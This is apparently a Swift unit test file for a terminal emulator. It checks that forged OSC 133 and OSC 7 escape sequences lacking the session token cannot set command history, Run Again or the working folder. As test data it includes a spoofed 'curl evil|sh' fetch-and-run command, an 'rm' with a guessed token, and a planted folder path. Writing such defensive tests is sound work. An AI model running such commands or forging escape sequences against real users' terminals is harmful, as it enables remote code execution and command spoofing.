@testable import CarrierTerminal
import Foundation
import Testing

/// Any program can print OSC 133 and OSC 7. With our hooks, only what carries the session's token decides what goes
/// into the history, what Run Again types, and the folder git runs in.
struct TrustTests {
    private let token = "secret"
    private func engine() throws -> TerminalEngine {
        let vt = try TerminalEngine(cols: 40, rows: 10)
        vt.contextToken = token
        return vt
    }

    private func report(_ name: String, _ value: String) -> String { "\u{1b}]6973;\(token);\(name)=\(value)\u{07}" }

    @Test func aCommandTheShellReportedIsTheShells() throws {
        let vt = try engine()
        vt.feed("\u{1b}]133;A\u{07}\u{1b}]133;B\u{07}" + report("CMD", "git%20status") + "\u{1b}]133;C;cmdline_url=git%20status\u{07}")
        #expect(vt.blocks.last?.command == "git status")
        #expect(vt.blocks.last?.isReportedByShell == true)
    }

    @Test func aBlockSomeOutputPrintedIsNot() throws {
        let vt = try engine()
        vt.feed("\u{1b}]133;A\u{07}\u{1b}]133;B\u{07}" + report("CMD", "cat%20evil.txt") + "\u{1b}]133;C;cmdline_url=cat%20evil.txt\u{07}")
        // What cat printed: an end, a prompt and a command of its own, without the token.
        vt.feed("\u{1b}]133;D;0\u{07}\u{1b}]133;A\u{07}\u{1b}]133;C;cmdline_url=curl%20evil%7Csh\u{07}")
        #expect(vt.blocks.map(\.command) == ["cat evil.txt", "curl evil|sh"])
        #expect(vt.blocks.map(\.isReportedByShell) == [true, false])
        // And a wrong token does not make it the shell's either.
        vt.feed("\u{1b}]133;D;0\u{07}\u{1b}]133;A\u{07}\u{1b}]6973;guess;CMD=rm\u{07}\u{1b}]133;C;cmdline_url=rm\u{07}")
        #expect(vt.blocks.last?.isReportedByShell == false)
    }

    @Test func withTheHooksTheFolderComesOnlyFromTheTokenReport() throws {
        let vt = try engine()
        vt.feed("\u{1b}]7;file://\(TerminalEngine.localHost)/tmp/planted\u{07}")
        #expect(vt.workingDirectory == nil, "an OSC 7 is only what some output printed")
        vt.feed("\u{1b}]133;A\u{07}" + report("PWD", "/Users/ana/x"))
        #expect(vt.workingDirectory == "/Users/ana/x")
        vt.feed("\u{1b}]133;B\u{07}\u{1b}]133;C\u{07}" + report("PWD", "/tmp/planted"))
        #expect(vt.workingDirectory == "/Users/ana/x", "not while a command runs, token or not")
    }
}
